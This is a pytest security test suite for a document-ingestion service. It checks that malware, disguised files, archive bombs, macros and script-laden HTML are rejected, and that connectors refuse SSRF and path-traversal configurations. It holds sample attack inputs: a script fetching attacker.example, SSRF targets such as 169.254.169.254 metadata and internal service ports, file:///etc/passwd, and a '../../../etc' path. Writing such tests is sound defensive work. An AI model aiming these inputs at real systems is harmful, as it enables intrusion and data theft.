"""Malicious and unsafe input: malware, disguised files, archive bombs, macros, scripts,
spreadsheet formulas, oversized uploads, SSRF via connectors."""
from __future__ import annotations

import io
import zipfile

import pytest
from support.live import Api, eicar, unique

pytestmark = pytest.mark.security


@pytest.fixture(scope="module")
def mgr() -> Api:
    return Api("manager.dev")


@pytest.fixture(scope="module")
def kb(mgr: Api) -> dict:
    return mgr.create_kb(unique("mal-kb"))


def _zip(entries: dict[str, bytes]) -> bytes:
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w", zipfile.ZIP_DEFLATED) as z:
        for k, v in entries.items():
            z.writestr(k, v)
    return buf.getvalue()


def test_malware_is_quarantined_and_never_parsed(mgr, kb):
    r = mgr.upload(kb["id"], "notes.txt", eicar())
    assert r.status_code == 202, r.text
    doc = mgr.wait_status(str(r.json()["document"]["id"]), {"quarantined", "failed", "review_required"})
    assert doc["status"] == "quarantined"
    v = mgr.get(f"/api/v1/documents/{doc['id']}/versions").json()[0]
    assert v["scan_result"]["clean"] is False and "Eicar" in (v["scan_result"]["signature"] or "")
    assert v["char_count"] is None  # never extracted
    assert mgr.get(f"/api/v1/documents/{doc['id']}/original").status_code == 409
    assert mgr.get(f"/api/v1/documents/{doc['id']}/extracted-text").status_code == 409
    job = mgr.get("/api/v1/jobs", params={"document_id": doc["id"]}).json()["items"][0]
    assert job["error_code"] == "malware_detected"
    assert mgr.post(f"/api/v1/jobs/{job['id']}/retry").status_code == 409


@pytest.mark.parametrize("name,data,code", [
    ("report.pdf", b"<html><script>alert(1)</script></html>", "signature_mismatch"),
    ("tool.exe", b"MZ\x90\x00", "unsupported_type"),
    ("archive.zip", b"PK\x03\x04", "unsupported_type"),
    ("notes.md", b"MZ\x90\x00\x03\x00\x00\x00", "signature_mismatch"),
    ("bomb.docx", _zip({"[Content_Types].xml": b"<Types/>", "word/document.xml": b"0" * (220 * 1024 * 1024)}), "archive_bomb"),
    ("macro.docx", _zip({"[Content_Types].xml": b"<Types/>", "word/document.xml": b"<w/>", "word/vbaProject.bin": b"\x00"}), "macro_detected"),
    ("data.json", b"{not json", "invalid_json"),
])
def test_disguised_and_dangerous_files_rejected(mgr, kb, name, data, code):
    r = mgr.upload(kb["id"], name, data)
    assert r.status_code in (400, 415), r.text
    assert r.json()["error"]["code"] == code


def test_oversized_upload_rejected(mgr, kb):
    r = mgr.upload(kb["id"], "big.txt", b"a" * (26 * 1024 * 1024))
    assert r.status_code == 413


def test_html_scripts_are_stripped_not_executed(mgr, kb):
    html = b"""<html><head><script>fetch('http://attacker.example/x')</script></head><body><main><h1>Synthetic page</h1>
    <p>Visible synthetic paragraph about VLAN tagging.</p><script>document.write('INJECTED-SCRIPT-TEXT')</script>
    <iframe src="http://attacker.example"></iframe></main></body></html>"""
    r = mgr.upload(kb["id"], "page.html", html)
    doc = mgr.wait_status(str(r.json()["document"]["id"]))
    text = mgr.get(f"/api/v1/documents/{doc['id']}/extracted-text").json()["text"]
    assert "VLAN tagging" in text and "INJECTED-SCRIPT-TEXT" not in text and "attacker.example" not in text


def test_original_download_is_not_rendered_inline_for_html(mgr, kb):
    items = mgr.get("/api/v1/documents", params={"kb_id": kb["id"]}).json()["items"]
    html_doc = next(d for d in items if d["original_filename"] == "page.html")
    r = mgr.get(f"/api/v1/documents/{html_doc['id']}/original")
    assert r.status_code == 200
    assert r.headers["content-disposition"].startswith("attachment")
    assert r.headers["content-type"] == "application/octet-stream"
    assert "sandbox" in r.headers["content-security-policy"]


@pytest.mark.parametrize("ctype,config", [
    ("website", {"urls": ["http://169.254.169.254/latest/meta-data/"], "allowed_hosts": ["169.254.169.254"]}),
    ("website", {"urls": ["http://localhost:8000/api/v1/me"], "allowed_hosts": ["localhost"]}),
    ("website", {"urls": ["http://rag-postgres:5432/"], "allowed_hosts": ["rag-postgres"]}),
    ("rest_api", {"url": "http://127.0.0.1:6379/", "allowed_hosts": ["127.0.0.1"]}),
    ("rest_api", {"url": "file:///etc/passwd"}),
    ("website", {"urls": ["https://not-allow-listed.example/"]}),
])
def test_connectors_block_ssrf(mgr, kb, ctype, config):
    r = mgr.post("/api/v1/connectors", json={"kb_id": kb["id"], "name": unique("ssrf"), "connector_type": ctype, "config": config})
    assert r.status_code == 400, r.text
    assert r.json()["error"]["code"] == "invalid_connector_config"


def test_fixture_connector_path_traversal_blocked(mgr, kb):
    r = mgr.post("/api/v1/connectors", json={"kb_id": kb["id"], "name": unique("trav"), "connector_type": "fixture",
                                             "config": {"path": "../../../etc"}})
    assert r.status_code == 400


def test_external_connectors_require_integration_contract(mgr, kb):
    r = mgr.post("/api/v1/connectors", json={"kb_id": kb["id"], "name": unique("kb"), "connector_type": "external_kb", "config": {}})
    assert r.status_code == 201 and "contract" in (r.json()["warning"] or "")
